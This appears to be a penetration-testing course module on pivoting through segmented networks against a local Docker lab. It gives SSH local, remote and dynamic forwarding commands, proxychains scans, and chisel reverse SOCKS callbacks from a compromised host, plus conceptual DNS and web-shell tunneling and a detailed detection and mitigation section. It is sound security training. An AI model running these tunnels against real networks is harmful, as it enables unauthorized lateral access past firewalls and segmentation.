# Advanced Tunneling

Course: PEN-200 (Penetration Testing with Kali Linux) · Module 15 · Level 200 (OSCP)

> Official description: *Establish covert channels, pivot through networks, evade detection, and
> maintain persistence during penetration tests with sophisticated tunneling protocols and
> techniques.*

Up to this module you have attacked machines you could already reach: you scanned them, exploited a
service, and escalated privileges (Modules 13 and 14). On a real engagement the first host you
compromise is almost never the one that matters. It is a web server in a DMZ, or a workstation on a
user VLAN, and the data you were hired to reach sits on a *different* network that your Kali box has
no route to. A firewall, a NAT boundary, or plain network segmentation stands between you and the
target.

**Tunneling and pivoting** are how you turn one foothold into reach across those boundaries. You do
not get a new network cable; you borrow the compromised host's position. Everything in this module is
about carrying your traffic *through* a machine you already control so that it emerges on a network
you otherwise cannot touch — and doing it over channels (SSH, HTTP) that a firewall is likely to let
out anyway.

This is one of the highest-value skills on the OSCP. The exam's Active Directory set is a "simulated
breach": you land on one host and must reach two more that are not directly routable. If you cannot
pivot, you cannot finish. The techniques here — SSH local/remote/dynamic forwarding, `proxychains`,
and `chisel` — are the ones you will reach for first, every time.

Everything is practised **only against a local, purpose-built range of containers you build and own**
(see `lab/`). Three Docker networks model a segmented enterprise; your Kali box is attached to just
one of them, so the segmentation is real and you genuinely have to tunnel to cross it. No packet ever
leaves your machine for a third party.

## Learning objectives

By the end of this module you should be able to:

1. **Recognise when you need a pivot** — read `ip route`, interface lists, and failed connections to
   tell "the service is down" apart from "I have no route to that network," and map the reachable
   vs. unreachable segments from a foothold.
2. **Use the three SSH forwarding modes deliberately** — local (`-L`), remote/reverse (`-R`), and
   dynamic/SOCKS (`-D`) — choosing the right one from the direction of the connection the firewall
   will permit, and chaining hops with `ProxyJump` (`-J`) for a double pivot.
3. **Drive non-proxy-aware tools through a pivot** with `proxychains`, including the TCP-scan
   constraints that SOCKS imposes on `nmap`.
4. **Tunnel when you have no SSH** using `chisel` reverse SOCKS and port forwards over an
   HTTP-looking channel, and explain when that beats SSH.
5. **Explain DNS and HTTP tunneling at the concept level** — how `dnscat2`/`iodine` and web shells
   like Neo-reGeorg smuggle a session through restrictive egress controls, and the latency/throughput
   price you pay.
6. **Describe the defensive view** — egress filtering, network segmentation, and the telemetry that
   exposes a tunnel (long-lived flows, SSH with forwarding, abnormal DNS volume, SOCKS fingerprints).

## Background

### Why a route is the thing you are missing

When `curl http://10.10.10.20/` hangs forever from your Kali box, it is tempting to conclude the
service is down. Usually it is not: your host simply has **no route** to `10.10.10.20`, so the SYN is
dropped on the floor (a timeout), rather than reaching the server and being refused (a fast
`connection refused`). Learning to read that difference is step one of pivoting:

```
curl: timeout / hang            -> no route, or a firewall silently dropping (needs a pivot)
curl: connection refused (fast) -> you reached the host; nothing is listening on that port
curl: returns data              -> you are already there; no pivot needed
```

A compromised host that straddles two networks — **dual-homed**, with two interfaces on two subnets —
is the bridge. Confirm it from the foothold:

```bash
ip -brief addr      # which networks does this box actually sit on?
ip route            # what can it route to that I cannot?
```

If the pivot has an interface on `10.10.10.0/24` and your Kali box does not, that subnet is your
prize and the pivot is your door into it.

```
   Kali (attacker)              pivot (compromised, dual-homed)        internal target
   172.30.0.10  --- dmz ---  172.30.0.20 | 10.10.10.10  --- internal ---  10.10.10.20
        |                                                                       ^
        +---- no route to 10.10.10.0/24 --------------------------------- X ----+
                          (you must tunnel through the pivot)
```

### Port forwarding vs. SOCKS proxying

There are two fundamentally different shapes of tunnel, and picking the wrong one wastes time:

- **Port forwarding** maps **one** `host:port` on one side to **one** `host:port` on the other. It is
  perfect when you know exactly the one service you want (e.g. "give me the internal web server's
  :80 on my own localhost"). It is clumsy when you want to enumerate — you would need a forward per
  port per host.
- **SOCKS proxying** (dynamic forwarding) hands you a *generic* proxy. Any tool that can speak SOCKS
  (or that you wrap in `proxychains`) can reach **any** host and port on the far side through that one
  proxy. This is what you want for enumeration and for running whole toolchains against an internal
  network.

Rule of thumb: **one known service → port forward; a whole network to explore → SOCKS.**

### The direction a firewall allows decides the tunnel

A firewall rarely blocks everything. It blocks *a direction*. The single most important question when
choosing between local, remote and dynamic forwarding is: **who is allowed to initiate the TCP
connection?**

- If **you can connect to the pivot** (it exposes SSH to you), you initiate the SSH session and use
  **local (`-L`)** or **dynamic (`-D`)** forwarding. Traffic you send goes *out from the pivot*.
- If **you cannot reach the pivot inbound** but the pivot can reach **you** (outbound 443/22 is open,
  inbound is filtered — the common NAT/egress-only case), you flip it: the pivot connects back to an
  SSH server on **your** box and sets up a **remote/reverse (`-R`)** forward. Now the pivot's
  internal network is exposed on *your* localhost.

```
-L  local:    you -> pivot ; forward a FAR service back to a port on YOUR side
-R  remote:   pivot -> you ; forward a far service from the pivot onto a port on YOUR side
-D  dynamic:  you -> pivot ; a SOCKS proxy on YOUR side that exits from the pivot
```

Memorise that table. Half of all pivoting mistakes are choosing `-L` when the firewall only permits
the direction that `-R` needs.

## Technique walkthroughs

In the examples below the pivot is reachable from Kali at `172.30.0.20` with SSH creds
`operator / operator123`, and the internal web server you want is `10.10.10.20:80`. These mirror the
lab.

### 1. SSH local port forward (`-L`) — pull one service to your localhost

**What:** bind a port on your Kali box; anything you send to it is carried over SSH and delivered to a
`host:port` chosen *from the pivot's perspective*.

**Why it works:** the SSH connection is already established from Kali to the pivot. The forward tells
the pivot's SSH daemon, "when my local 8080 gets a connection, open a socket to `10.10.10.20:80` and
splice them together." The pivot does have a route to `10.10.10.20`, so the request lands.

```bash
# syntax: -L [bind_addr:]local_port:dest_host:dest_port user@pivot
ssh -N -L 8080:10.10.10.20:80 operator@172.30.0.20
#   -N = no remote shell, just hold the tunnel open
```

Now, in a second terminal on Kali:

```bash
curl http://127.0.0.1:8080/
# <h1>Acme Internal Intranet</h1> ... Internal flag: FLAG{...}
```

`dest_host` is resolved and connected **on the pivot**, which is the whole point — `10.10.10.20` means
nothing to Kali but everything to the pivot.

### 2. SSH dynamic forward (`-D`) + proxychains — a SOCKS pivot for the whole subnet

**What:** `-D` turns the SSH session into a **SOCKS proxy** listening on your Kali box. Instead of one
fixed destination, you now have a generic exit point on the internal network.

```bash
ssh -N -D 1080 operator@172.30.0.20
# SOCKS5 proxy now listening on 127.0.0.1:1080, exiting from the pivot
```

Proxy-aware tools can use it directly (`curl --socks5-hostname 127.0.0.1:1080 http://10.10.10.20/`).
For everything else, **`proxychains`** intercepts the program's socket calls and routes them through
the proxy. Point its config at your SOCKS port:

```
# /etc/proxychains4.conf
strict_chain
proxy_dns
[ProxyList]
socks5  127.0.0.1 1080
```

```bash
proxychains curl http://10.10.10.20/
proxychains nmap -sT -Pn -p 22,80,443 10.10.10.20
```

Two constraints you *must* internalise, because they bite everyone once:

- **SOCKS carries TCP, not raw packets.** `nmap`'s default SYN scan (`-sS`), OS detection, and
  UDP/ICMP do **not** work through a SOCKS proxy. You must use a TCP connect scan (`-sT`) and skip
  host discovery (`-Pn`). It is slower; scan few ports.
- **DNS.** `proxy_dns` pushes name resolution through the tunnel so you do not leak internal
  hostnames to your local resolver (and so names actually resolve on the far side). Prefer IPs where
  you can.

This one SOCKS proxy is the workhorse of a pivot: enumerate with it, then throw your web tools,
`crackmapexec`, `impacket`, etc. at the internal net through `proxychains`.

### 3. SSH remote/reverse forward (`-R`) — when you can't reach the pivot inbound

**What:** the compromised host dials **back** to an SSH server you run, and asks *that* server to open
a listening port. Traffic to that port is carried to the compromised host and on to its internal
target. Use this whenever inbound to the foothold is filtered but outbound is not — the typical
egress-only / behind-NAT situation.

On your Kali box, run an SSH server and have a local account the pivot can log into (lab: `kali`):

```bash
service ssh start           # start sshd on Kali
```

From the compromised pivot, connect out to Kali and set up the reverse forward:

```bash
# on the pivot:
# -R [bind:]remote_port:dest_host:dest_port  user@your_kali
ssh -N -R 9090:10.10.10.20:80 kali@172.30.0.10
```

Back on Kali, the internal service is now on your own localhost:

```bash
curl http://127.0.0.1:9090/
```

Note the inversion: with `-L` *you* chose the bind port on your side and *you* initiated; with `-R`
the *pivot* initiated and the bind port opens on your side because you asked for it. Modern OpenSSH
also supports **reverse dynamic** forwarding (`ssh -R 1080` with no destination) to get a SOCKS proxy
on your side that exits from the pivot — the egress-only equivalent of `-D`.

### 4. Double pivot with ProxyJump (`-J`) — reaching a second hop

The internal web host is itself dual-homed onto a *backend* network that only it can reach. To get
there you pivot twice. `ProxyJump` chains SSH hops cleanly:

```bash
# Kali -> pivot -> webint, and open a SOCKS proxy that exits from webint:
ssh -J operator@172.30.0.20 -N -D 1081 svc@10.10.10.20
#   -J runs the first hop automatically as a jump host
#   -D 1081 gives you a SOCKS proxy on Kali that emerges on the BACKEND network
```

Then reach the deep host (point a proxychains entry at `1081`):

```bash
proxychains curl http://10.20.20.20/
```

Conceptually you have built: `Kali → pivot → webint → backend`. Older workflows do this by nesting a
second `ssh -D` *through* the first `proxychains`; `-J` is the modern, less error-prone way.

### 5. chisel — tunnel when there is no SSH

Not every foothold gives you SSH. A web server you popped may only let you run commands as a service
account with no shell daemon, but it can still make an **outbound** TCP connection. `chisel` builds a
tunnel over a single HTTP/WebSocket connection, which also sails through many egress proxies.

Run the server on your Kali box (it listens; `--reverse` lets clients request reverse tunnels):

```bash
# on Kali:
chisel server --reverse --port 8000
```

On the compromised pivot, run the client and ask for a **reverse SOCKS** proxy:

```bash
# on the pivot (connecting OUT to Kali):
chisel client 172.30.0.10:8000 R:1080:socks
#   R:1080:socks => open a SOCKS5 proxy on KALI's :1080, exiting from the pivot
```

Now `proxychains` (pointed at `127.0.0.1:1080`) reaches the internal network exactly as with `ssh -D`
— but the only connection that crossed the boundary was the pivot's *outbound* one to Kali. chisel
can also do plain reverse port forwards (`R:9090:10.10.10.20:80`). Match the binary version on both
ends.

### 6. DNS and HTTP tunneling (concepts)

When egress is tightly filtered — only DNS, or only web traffic via a proxy, is allowed out — you
tunnel inside a protocol the firewall trusts.

- **DNS tunneling** (`dnscat2`, `iodine`): data is encoded into DNS queries and the answers of a
  domain whose authoritative server you control. Because many networks resolve *any* external name
  through their own resolver, this often escapes even when direct outbound TCP is blocked. The price
  is brutal latency and tiny throughput — fine for a C2 heartbeat or a small file, painful for a
  shell. Telltale signs defenders watch for: a flood of long, high-entropy `TXT`/`A` subdomain
  lookups to one domain.
- **HTTP tunneling / web-shell SOCKS** (`Neo-reGeorg`, `reGeorg`, `tunna`): you upload a small script
  (a `.php`/`.aspx`/`.jsp` tunnel endpoint) to a web server you have compromised; a local client then
  turns requests to that URL into a SOCKS proxy. All traffic looks like ordinary HTTP(S) POSTs to a
  web app, so it blends with normal web egress. chisel is the lighter-weight cousin of this idea when
  you can run a binary.

You are not expected to build these from scratch at the 200 level, but you must know they exist, what
problem they solve (restrictive egress), and their cost (latency, noise), because the exam and real
engagements will occasionally give you nothing but DNS or a web proxy to work with.

## Tools reference

| Tool | Purpose | Key flags | One-line example |
|------|---------|-----------|------------------|
| `ssh -L` | Local port forward (pull one service to you) | `-N` hold open, `-f` background | `ssh -N -L 8080:10.10.10.20:80 operator@172.30.0.20` |
| `ssh -R` | Reverse forward (pivot dials back to you) | `-N`, `GatewayPorts` | `ssh -N -R 9090:10.10.10.20:80 kali@172.30.0.10` |
| `ssh -D` | Dynamic SOCKS proxy on your side | `-N`, port = SOCKS listener | `ssh -N -D 1080 operator@172.30.0.20` |
| `ssh -J` | ProxyJump — chain hops for a double pivot | `-J user@hop1[,user@hop2]` | `ssh -J operator@172.30.0.20 -D 1081 svc@10.10.10.20` |
| `proxychains` | Force any tool through a SOCKS/HTTP proxy | `/etc/proxychains4.conf`, `-f cfg` | `proxychains nmap -sT -Pn -p80 10.10.10.20` |
| `chisel server` | Tunnel endpoint on your box | `--reverse`, `--port` | `chisel server --reverse --port 8000` |
| `chisel client` | Build the tunnel from the foothold | `R:1080:socks`, `R:lport:host:rport` | `chisel client 172.30.0.10:8000 R:1080:socks` |
| `ssh -w` | Layer-3 tun VPN over SSH (full routing) | needs `tun` + root both ends | `ssh -w 0:0 root@pivot` (advanced) |
| `sshuttle` | "Poor-man's VPN" — route a subnet over SSH | `-r user@pivot SUBNET` | `sshuttle -r operator@172.30.0.20 10.10.10.0/24` |

`proxychains` modes worth knowing: `strict_chain` (use the proxies in order, all must be up),
`dynamic_chain` (skip dead ones), `proxy_dns` (resolve names through the tunnel), `quiet_mode`
(suppress the per-connection log).

## Common pitfalls

- **Confusing `-L` and `-R`.** Decide from the *allowed connection direction*, not from habit. Inbound
  to the pivot open → `-L`/`-D`; only outbound from the pivot → `-R`.
- **Destination resolved on the wrong side.** In `-L host:port`, `host` is resolved **by the pivot**.
  Putting your own view of an internal name/IP there, when it differs from the pivot's, silently
  fails.
- **SYN-scanning through SOCKS.** `nmap -sS` sends raw packets; SOCKS only relays TCP connections. Use
  `-sT -Pn`, limit the ports, and expect it to be slow. UDP and OS detection will not work either.
- **Forgetting `-Pn`.** Through a proxy, `nmap`'s ping host-discovery is meaningless; without `-Pn` it
  may mark live hosts as down and skip them.
- **No SSH server running on your side for `-R`.** The reverse forward needs *your* `sshd` up and an
  account the pivot can authenticate to. `service ssh start` is step zero.
- **`GatewayPorts` / bind address.** By default a forwarded listener binds to `127.0.0.1`. If you need
  another host to hit it (rare in a solo lab, common with a team), you need `GatewayPorts` and a
  `0.0.0.0` bind — understand the exposure before you do it.
- **Mismatched chisel versions.** Client and server negotiate a protocol; a version skew fails with a
  confusing handshake error. Ship the same pinned binary to both ends.
- **Leaving tunnels up.** Long-lived forwards are both an operational footgun and a detection signal.
  Tear them down when done; on the exam, a stale forward on a reused port causes "address already in
  use" head-scratching.
- **Proxychains DNS leaks.** Without `proxy_dns`, internal name lookups go to your local resolver —
  they fail *and* they are a giveaway. Prefer IPs.

## Detection and mitigation

Tunneling is loud if anyone is looking, and most of the controls that stop it are configuration, not
products.

**Egress filtering.** The root cause that makes reverse tunnels and DNS/HTTP tunneling necessary is
also the control that stops them: a default-deny outbound policy. Hosts in a server segment rarely
need to open arbitrary outbound connections to the internet. Allow only the egress that a role
requires (a web server talks to its database and patch mirror, nothing else), force web traffic
through an authenticating proxy that does TLS inspection and category/destination control, and run DNS
only through sanctioned internal resolvers that log and rate-limit. An egress-only reverse shell dies
if it has nowhere to dial out to.

**Network segmentation and least-route.** The entire module exists because the pivot could route to a
network the attacker could not. Enforce that boundary in the fabric, not just in hope: put the
internal and backend tiers behind firewalls/ACLs/VLANs that permit only the specific flows each tier
needs, deny lateral east-west traffic between peers, and ensure a DMZ host cannot initiate
connections *deeper* into the network. Micro-segmentation shrinks what any single compromised host can
reach, so one foothold no longer equals the whole estate.

**Detecting the tunnels themselves:**

- **Long-lived, steady flows.** Interactive tunnels and SOCKS pivots produce persistent connections
  with traffic in both directions over hours. NetFlow/Zeek `conn.log` analytics for unusually
  long-duration or high-volume sessions, especially from server-class hosts, surface them.
- **SSH with forwarding / unexpected SSH.** On the *host*, forwarding shows up in `sshd` behaviour and
  process arguments (`ssh -R`, `-L`, `-D`, `-J` on command lines); audit `AllowTcpForwarding no` and
  `GatewayPorts no` on hosts that have no business forwarding. SSH originating *from* a web server to
  the internet is itself an anomaly.
- **Reverse-shell / callback patterns.** A server initiating outbound to an unusual destination/port,
  particularly to a cloud/VPS IP, is a classic reverse-tunnel tell.
- **Abnormal DNS.** DNS tunneling shows as a high volume of lookups to one domain, long labels, high
  entropy, and heavy `TXT`/`NULL` use. Resolver logging plus entropy/length analytics (or tools like
  Zeek's DNS analyzer) catch it.
- **Proxy/HTTP anomalies.** Web-shell tunnels generate repetitive POSTs to one endpoint with
  binary-ish bodies; WAF/proxy logs and the sudden appearance of a new `.php`/`.aspx` under a web root
  (file-integrity monitoring) expose both the tunnel and the shell that hosts it.
- **Host artifacts.** New long-running listeners (`ss -tlnp`), unexpected binaries like `chisel`, and
  localhost-bound forwarded ports are visible to EDR and basic host hygiene checks.

Mapped to MITRE ATT&CK, these are **T1572 Protocol Tunneling**, **T1090 Proxy** (incl. T1090.001
Internal Proxy, T1090.002 External Proxy), **T1071.004 DNS** as an application-layer C2 channel, and
**T1048 Exfiltration Over Alternative Protocol**.

## Key takeaways

- A failed connection from Kali is usually a **missing route**, not a dead service. Read `ip route`
  and the timeout-vs-refused distinction before assuming anything.
- Choose the SSH forwarding mode from the **direction the firewall allows**: inbound-to-pivot →
  `-L`/`-D`; outbound-only pivot → `-R`.
- **One known service → port forward; a whole network to explore → SOCKS (`-D`) + `proxychains`.**
- Through SOCKS, scan with `nmap -sT -Pn` on a short port list; no raw-packet, UDP, or OS scans.
- `ProxyJump` (`-J`) chains hops cleanly for a double pivot; `chisel` reverse SOCKS covers the case
  where you have no SSH but do have outbound.
- DNS/HTTP tunneling trades throughput for reach when egress is tightly filtered — know the trade-off.
- Defensively, segmentation and default-deny **egress** are the controls that matter; tunnels are
  detectable as long-lived flows, anomalous SSH/DNS, and new host listeners.

## Further reading

- OpenSSH `ssh(1)` manual — `-L`, `-R`, `-D`, `-J`, `-w`, and `GatewayPorts`:
  <https://man.openbsd.org/ssh>
- OpenSSH `sshd_config(5)` — `AllowTcpForwarding`, `GatewayPorts`, `PermitOpen`:
  <https://man.openbsd.org/sshd_config>
- proxychains-ng documentation: <https://github.com/rofl0r/proxychains-ng>
- chisel: <https://github.com/jpillora/chisel>
- sshuttle: <https://github.com/sshuttle/sshuttle>
- Neo-reGeorg (HTTP tunnel): <https://github.com/L-codes/Neo-reGeorg> · dnscat2:
  <https://github.com/iagox86/dnscat2> · iodine: <https://github.com/yarrick/iodine>
- SOCKS protocol: RFC 1928 (SOCKS5), RFC 1929 (username/password auth).
- MITRE ATT&CK: T1572 Protocol Tunneling, T1090 Proxy, T1071.004 DNS, T1048 Exfiltration Over
  Alternative Protocol — <https://attack.mitre.org/>
